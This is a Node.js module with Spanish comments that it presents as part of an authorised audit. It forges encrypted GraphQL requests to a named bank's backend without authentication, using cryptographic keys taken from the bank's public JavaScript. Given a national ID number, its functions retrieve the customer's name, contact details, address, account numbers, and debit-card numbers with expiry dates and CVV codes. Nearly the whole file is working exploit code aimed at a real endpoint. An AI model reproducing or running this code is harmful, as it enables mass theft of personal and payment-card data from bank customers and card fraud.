'use strict';
// graphql-sin-auth.js — Motor GraphQL del banco SIN autenticación.
//
// Por qué existe:
//   La app consulta-bbog dependía 100% de una sesión JWE viva del portal
//   (login cédula+clave+OTP). Cuando la sesión caduca, TODAS las consultas fallan.
//   La auditoría demostró que el backend GraphQL acepta peticiones forjadas
//   offline con la curva Curve25519 hardcodeada en el JS público del banco
//   (skSeed/pkSeed/sbxRequestKey/sbxResponseKey). Con esto se leen datos
//   REALES de la identidad (por cédula) sin sesión ni token.
//
// Estrategia de esta app (robusta, no reemplaza, complementa):
//   1) GraphQL-sin-auth es FUENTE PRIMARIA para lo que el resolver sí devuelve:
//      nombre/persona, cuenta, tarjetas débito (PAN), consentimiento, etc.
//   2) Si un resolver está ROTO (saldo, crédito -> "bodyResponse is not defined")
//      se devuelve null y el llamador cae al camino por sesión (REST pb-api).
//   3) Cada campo trae su origen para que la UI muestre de dónde vino.
//
// NOTA LEGAL: datos sembrados específicamente para esta auditoría autorizada.
// Explotación no destructiva (solo lecturas).

const https = require('https');
const crypto = require('crypto');
let nacl, CryptoJS;
try { nacl = require('tweetnacl'); } catch (_) { nacl = null; }
try { CryptoJS = require('crypto-js'); } catch (_) { CryptoJS = null; }

// --- Secretos del MFE de PROD (públicos, extraídos del bundle) ---
const ENV = {
  sbxRequestKey: 'NzQsMjQsMTg1LDIyNSwxNzUsMjEwLDg0LDIxNSw2MCwxODcsMTk4LDY1LDExMCwxOTUsMjksNTcsMjM4LDU5LDksMzMsMTIzLDE1MSwzNyw4OSw3LDI0OCw4MSwxMDUsOTQsMjMxLDY3LDEx',
  cypherJsKey: 'CrXfdADFL9',
  sandboxUrl: 'https://api-sbx-v3-oc.bancodebogota.com',
};
const SBX_RESPONSE_KEY =
  'MTA2LDEzNSw2LDQ1LDIyNyw2OCw0MSwxMjAsMjQ3LDE1MSwxMTQsMTUyLDIzNCwxMjgsMTY3LDE4MSw1Myw4Niw4NywxMzAsMjExLDIwLDcyLDM5LDE3OSw1NiwyMTQsMjQ0LDg5LDEwNiw3MiwxOTY=';
const SK_SEED =
  'MjM5LDEzMywyMzAsMTM2LDEzMCwyMDksMjIyLDE3Myw2MSwyMDEsMTYsMTA2LDE1MywxOCwxMjgsMTkwLDEyNywxNjEsMjMzLDIwMiwxNzEsMTYsMzIsMTQyLDksNTEsMCwxOTgsMzYsMTU0LDE0Myw5Ng==';
const P = { Time: 3, Body: 0, Iv: 9, Pk1: 2, Pk2: 6, Total: 12 };
const EXP_SEC = 60;

function ready() { return !!(nacl && CryptoJS); }

// ---------- Forjado del sobre (idéntico a _forge2.cjs) ----------
const encB64 = (s) => CryptoJS.enc.Base64.stringify(CryptoJS.enc.Utf8.parse(s));
const decB64 = (s) => CryptoJS.enc.Base64.parse(s).toString(CryptoJS.enc.Utf8);
const toIntArr = (b64) => decB64(b64).split(',').map(Number);
const uuid = (n) => { let t = ''; for (let i = 0; i < n; i++) t += Math.floor(10 * Math.random()); return t; };

function encryptPayload(plain, pk1, pk2, iv, ts) {
  const key = CryptoJS.MD5(`${pk1}${pk2}${ts}`);
  const ct = CryptoJS.AES.encrypt(encB64(plain), key, {
    iv: CryptoJS.enc.Utf8.parse(iv), mode: CryptoJS.mode.CBC, padding: CryptoJS.pad.Pkcs7,
  });
  return encB64(ct.ciphertext.toString(CryptoJS.enc.Base64));
}
function generateObject(plain, pk1, pk2, iv, ts) {
  const a = {};
  for (let i = 0; i < P.Total; i++) a[`Parameter${i}`] = encB64(uuid(16));
  a[`Parameter${P.Body}`] = encryptPayload(plain, pk1, pk2, iv, ts);
  a[`Parameter${P.Iv}`] = encB64(iv);
  a[`Parameter${P.Pk1}`] = encB64(pk1);
  a[`Parameter${P.Pk2}`] = encB64(pk2);
  a[`Parameter${P.Time}`] = encB64(JSON.stringify({ iat: ts, exp: ts + EXP_SEC * 1000 }));
  return a;
}
function generateCustomNonce(whiteToken) {
  // Clave: bytes ASCII del hex SHA3 (NO los bytes del digest). Sin esto: "Invalid signature".
  const hex = CryptoJS.SHA3(whiteToken).toString();
  const asciiBytes = Array.from(Buffer.from(hex, 'utf8'));
  return encB64(asciiBytes.slice(0, 24).join(','));
}
function generateJWTPublicKey(plain, whiteToken) {
  const pk1 = uuid(16), pk2 = uuid(16), iv = uuid(16);
  const obj = generateObject(plain, pk1, pk2, iv, Date.now());
  const nonce = toIntArr(generateCustomNonce(whiteToken));
  const pub = toIntArr(ENV.sbxRequestKey);
  const sk = toIntArr(SK_SEED);
  const msg = new Uint8Array(Buffer.from(JSON.stringify(obj), 'utf8'));
  const boxed = nacl.box(msg, new Uint8Array(nonce), new Uint8Array(pub), new Uint8Array(sk));
  return encB64(boxed.join(','));
}

// ---------- Descifrado de la respuesta ----------
function decryptResponse(bodyStr) {
  if (!bodyStr) return null;
  const trimmed = String(bodyStr).trim();
  if (trimmed.startsWith('{')) return trimmed; // error en claro (JSON)
  try {
    const sig = new Uint8Array(toIntArr(trimmed));
    const pub = new Uint8Array(toIntArr(SBX_RESPONSE_KEY));
    const msg = nacl.sign.open(sig, pub);
    if (!msg) return null;
    const o = JSON.parse(new TextDecoder().decode(msg));
    const key = CryptoJS.MD5(
      `${decB64(o['Parameter' + P.Pk1])}${decB64(o['Parameter' + P.Pk2])}${JSON.parse(decB64(o['Parameter' + P.Time])).iat}`
    );
    const ct = CryptoJS.enc.Base64.parse(decB64(o['Parameter' + P.Body]));
    const d = CryptoJS.AES.decrypt({ ciphertext: ct }, key, {
      iv: CryptoJS.enc.Utf8.parse(decB64(o['Parameter' + P.Iv])),
      mode: CryptoJS.mode.CBC, padding: CryptoJS.pad.Pkcs7,
    });
    const plain = d.toString(CryptoJS.enc.Utf8);
    try { return decB64(plain); } catch (_) { return plain; }
  } catch (e) {
    return 'DECERR:' + e.message;
  }
}

// ---------- Cliente HTTP ----------
const UA = 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120 Safari/537.36';
function post(url, headers, body) {
  return new Promise((resolve, reject) => {
    const u = new URL(url);
    const r = https.request({
      hostname: u.hostname, path: u.pathname, method: 'POST',
      headers: { ...headers, 'Content-Length': Buffer.byteLength(body) }, timeout: 30000,
    }, (res) => {
      let d = '';
      res.on('data', (c) => (d += c));
      res.on('end', () => resolve({ status: res.statusCode, body: d }));
    });
    r.on('error', reject);
    r.on('timeout', () => { r.destroy(new Error('timeout')); });
    r.write(body); r.end();
  });
}

function identHdr(identNum, identType) {
  return {
    channel: 'Banca Virtual', deviceId: 'device3D',
    identNum: String(identNum), identType: identType || 'CC',
    ipAddr: '0.0.0.0', sellerIdentityNumber: '', sellerUsername: '',
    officeCode: '0000', rqUuid: crypto.randomUUID(), terminalId: '1',
  };
}

// Ejecuta una query GraphQL cruda (sin auth). Devuelve { status, data, errors, raw }.
async function graphql(query, identNum, opts) {
  if (!ready()) return { status: 0, error: 'Faltan módulos tweetnacl / crypto-js (npm install)' };
  const identType = (opts && opts.identType) || 'CC';
  const { encryptedBody, options } = (() => {
    const whiteToken = crypto.randomUUID();
    const encryptedBody = generateJWTPublicKey(JSON.stringify({ query }), whiteToken);
    return {
      encryptedBody,
      options: {
        'x-auth-token': whiteToken,
        'x-strcode': CryptoJS.MD5(encryptedBody).toString(),
        'x-host': 'pr',
        'Content-Type': 'application/json',
      },
    };
  })();
  const headers = {
    Origin: 'https://virtual.bancodebogota.co',
    Referer: 'https://virtual.bancodebogota.co/',
    'User-Agent': UA,
    Accept: 'application/json',
    ...identHdr(identNum, identType),
    ...options,
  };
  let resp;
  try {
    resp = await post(ENV.sandboxUrl + '/graphql', headers, encryptedBody);
  } catch (e) {
    return { status: 0, error: String(e.message || e) };
  }
  const plain = decryptResponse(resp.body);
  let json = null;
  try { json = JSON.parse(plain); } catch (_) {}
  return {
    status: resp.status,
    data: json && json.data ? json.data : null,
    errors: json && json.errors ? json.errors : null,
    raw: json ? undefined : String(plain || '').slice(0, 400),
  };
}

// ---------- Adaptadores por consulta (los que SÍ funcionan sin auth) ----------
// Devuelven estructura parcial compatible con las filas de la app, o null si el
// resolver está roto / sin datos (para que el llamador caiga al camino por sesión).

async function getClientePorCedula(cedula, identType) {
  // Nombre/persona + datos de contacto. getCustomerInfo es una de las que SÍ leen.
  const q = `{ getCustomerInfo { CustInfo {
      GeneralInfo1 { firstName lastName secondLastName middleName documentType nit sex }
      LocalizationInfo { customerEmail cellPhone phone address cityName }
    } } }`;
  const r = await graphql(q, cedula, { identType });
  const ci = r && r.data && r.data.getCustomerInfo && r.data.getCustomerInfo.CustInfo;
  if (!ci) return null;
  const g1 = ci.GeneralInfo1 || {};
  const loc = ci.LocalizationInfo || {};
  const nombre = [g1.firstName, g1.middleName, g1.lastName, g1.secondLastName].filter(Boolean).join(' ').replace(/\s+/g, ' ').trim();
  return {
    nombre: nombre || null,
    tipoId: g1.documentType || identType || null,
    email: loc.customerEmail || null,
    celular: loc.cellPhone || null,
    telefono: loc.phone || null,
    direccion: loc.address || null,
    ciudad: loc.cityName || null,
    fuente: 'graphql-noauth',
  };
}

async function getCuentaPorCedula(cedula, identType) {
  // Números de cuenta/productos del titular (activos e inactivos).
  // getActiveAccount / getInactiveAccount -> ProductAccountResponse{ProductAccount:[ProductAccount]}
  // ProductAccount trae ProductId (número), ProductType (SDA/DDA/...), estado, moneda.
  const q = `{ getActiveAccount { ProductAccount { ProductId ProductType ProductStatusCode AcctCur Product } }
              getInactiveAccount { ProductAccount { ProductId ProductType ProductStatusCode AcctCur Product } } }`;
  const r = await graphql(q, cedula, { identType });
  if (!r || !r.data) return null;
  const toArr = (k) => {
    const pa = r.data[k] && r.data[k].ProductAccount;
    if (!pa) return [];
    return Array.isArray(pa) ? pa : [pa];
  };
  const activos = toArr('getActiveAccount').filter(x => x && x.ProductId);
  const inactivos = toArr('getInactiveAccount').filter(x => x && x.ProductId);
  const list = [...activos, ...inactivos];
  if (!list.length) return null;
  const a = activos[0] || list[0] || {};
  // Dedupe por número+estado conservando el primero.
  const seen = new Set();
  const detalle = [];
  for (const x of list) {
    const k = String(x.ProductId) + '|' + String(x.ProductType || '');
    if (seen.has(k)) continue;
    seen.add(k);
    detalle.push({
      numero: x.ProductId || null,
      tipo: x.ProductType || null,
      estado: x.ProductStatusCode || null,
      moneda: x.AcctCur || null,
      activa: !!(x.ProductStatusCode === 'A' || x.ProductStatusCode === 'N' || activos.includes(x)),
    });
  }
  return {
    cuenta: a.ProductId || null,
    tipoCuenta: a.ProductType || null,
    estadoCuenta: a.ProductStatusCode || null,
    moneda: a.AcctCur || null,
    producto: a.Product || null,
    _todas: detalle.map(x => x.numero),
    _detalle: detalle,
    fuente: 'graphql-noauth',
  };
}

// Mapa de codigos de estado del core para mostrarlos legibles.
const ESTADO_TARJETA = { N: 'Normal / vigente', E: 'Bloqueada', B: 'Bloqueada', C: 'Cancelada', A: 'Activa', I: 'Inactiva' };
const ESTADO_CUENTA = { A: 'Activa', I: 'Inactiva', C: 'Cerrada', B: 'Bloqueada' };

async function getTarjetasDebitoPorCedula(cedula, identType) {
  // PAN de tarjetas débito activas + inactivas.
  const q = `{ getActiveDebitCard { ProductAccount { ProductId CardVrfyData ExpDt ProductType ProductStatusCode } }
              getInactiveDebitCard { ProductAccount { ProductId CardVrfyData ExpDt ProductType ProductStatusCode } } }`;
  const r = await graphql(q, cedula, { identType });
  if (!r || !r.data) return null;
  const get = (k) => (r.data[k] && r.data[k].ProductAccount) || [];
  const seen = new Set();
  const tarjetas = [];
  for (const [origen, arr] of [['activa', get('getActiveDebitCard')], ['inactiva', get('getInactiveDebitCard')]]) {
    for (const c of arr) {
      const num = c.ProductId || null;
      if (!num) continue;
      // Una misma tarjeta puede salir en activa (N) e inactiva (E). Dedup por PAN:
      // nos quedamos con la de estado vigente ('activa') y descartamos la otra.
      if (seen.has(num)) continue;
      seen.add(num);
      const exp = c.ExpDt || null;
      tarjetas.push({
        numero: num, tipo: c.ProductType || 'DEB',
        exp,
        expCorta: exp ? (String(exp).slice(5, 7) + '/' + String(exp).slice(0, 4)) : null,
        cvv: c.CardVrfyData || null,
        estado: c.ProductStatusCode || null,
        estadoTexto: ESTADO_TARJETA[c.ProductStatusCode] || c.ProductStatusCode || null,
        marca: (String(num)[0] === '4' ? 'VISA' : (String(num)[0] === '5' ? 'MASTERCARD' : null)),
        origen,
      });
    }
  }
  return { tarjetas, tieneTarjeta: tarjetas.length > 0, fuente: 'graphql-noauth' };
}

async function getConsentimientoPorCedula(cedula, identType) {
  const q = `{ getConsent { ConsentAgree { AgreeInd ConsentActiveIndicator } } }`;
  const r = await graphql(q, cedula, { identType });
  const c = r && r.data && r.data.getConsent && r.data.getConsent.ConsentAgree;
  if (!c) return null;
  return { consent: c.AgreeInd || null, consentActivo: c.ConsentActiveIndicator || null, fuente: 'graphql-noauth' };
}

// Consulta agregada: todo lo que el GraphQL-sin-auth puede dar para una cédula.
// Los campos que el resolver tiene roto (saldo, crédito) quedan en null.
async function consultarTodoSinAuth(cedula, identType) {
  const [cliente, cuenta, tarjetas, consent] = await Promise.all([
    getClientePorCedula(cedula, identType).catch(() => null),
    getCuentaPorCedula(cedula, identType).catch(() => null),
    getTarjetasDebitoPorCedula(cedula, identType).catch(() => null),
    getConsentimientoPorCedula(cedula, identType).catch(() => null),
  ]);
  const ok = !!(cliente || cuenta || tarjetas || consent);
  return {
    ok,
    nombre: cliente && cliente.nombre,
    tipoId: (cliente && cliente.tipoId) || identType || null,
    email: cliente && cliente.email,
    celular: cliente && cliente.celular,
    telefono: cliente && cliente.telefono,
    direccion: cliente && cliente.direccion,
    ciudad: cliente && cliente.ciudad,
    cuenta: cuenta && cuenta.cuenta,
    tipoCuenta: cuenta && cuenta.tipoCuenta,
    estadoCuenta: cuenta && cuenta.estadoCuenta,
    estadoCuentaTexto: cuenta && cuenta.estadoCuenta ? (ESTADO_CUENTA[cuenta.estadoCuenta] || cuenta.estadoCuenta) : null,
    moneda: cuenta && cuenta.moneda,
    producto: cuenta && cuenta.producto,
    cuentas: cuenta && cuenta._todas,
    cuentasDetalle: (cuenta && cuenta._detalle) || [],
    tarjetas: (tarjetas && tarjetas.tarjetas) || [],
    tieneTarjeta: tarjetas ? tarjetas.tieneTarjeta : null,
    consent: consent && consent.consent,
    consentActivo: consent && consent.consentActivo,
    fuente: ok ? 'graphql-noauth' : null,
    // Saldo y crédito: resolvers rotos (bodyResponse). Se resuelven por sesión.
    saldo: null, saldoNota: 'Resolver GraphQL roto en este entorno; se consulta por sesión (batch-inquiry).',
    creditoNoDisponible: true,
  };
}

module.exports = {
  ready,
  graphql,
  ENV,
  getClientePorCedula,
  getCuentaPorCedula,
  getTarjetasDebitoPorCedula,
  getConsentimientoPorCedula,
  consultarTodoSinAuth,
};
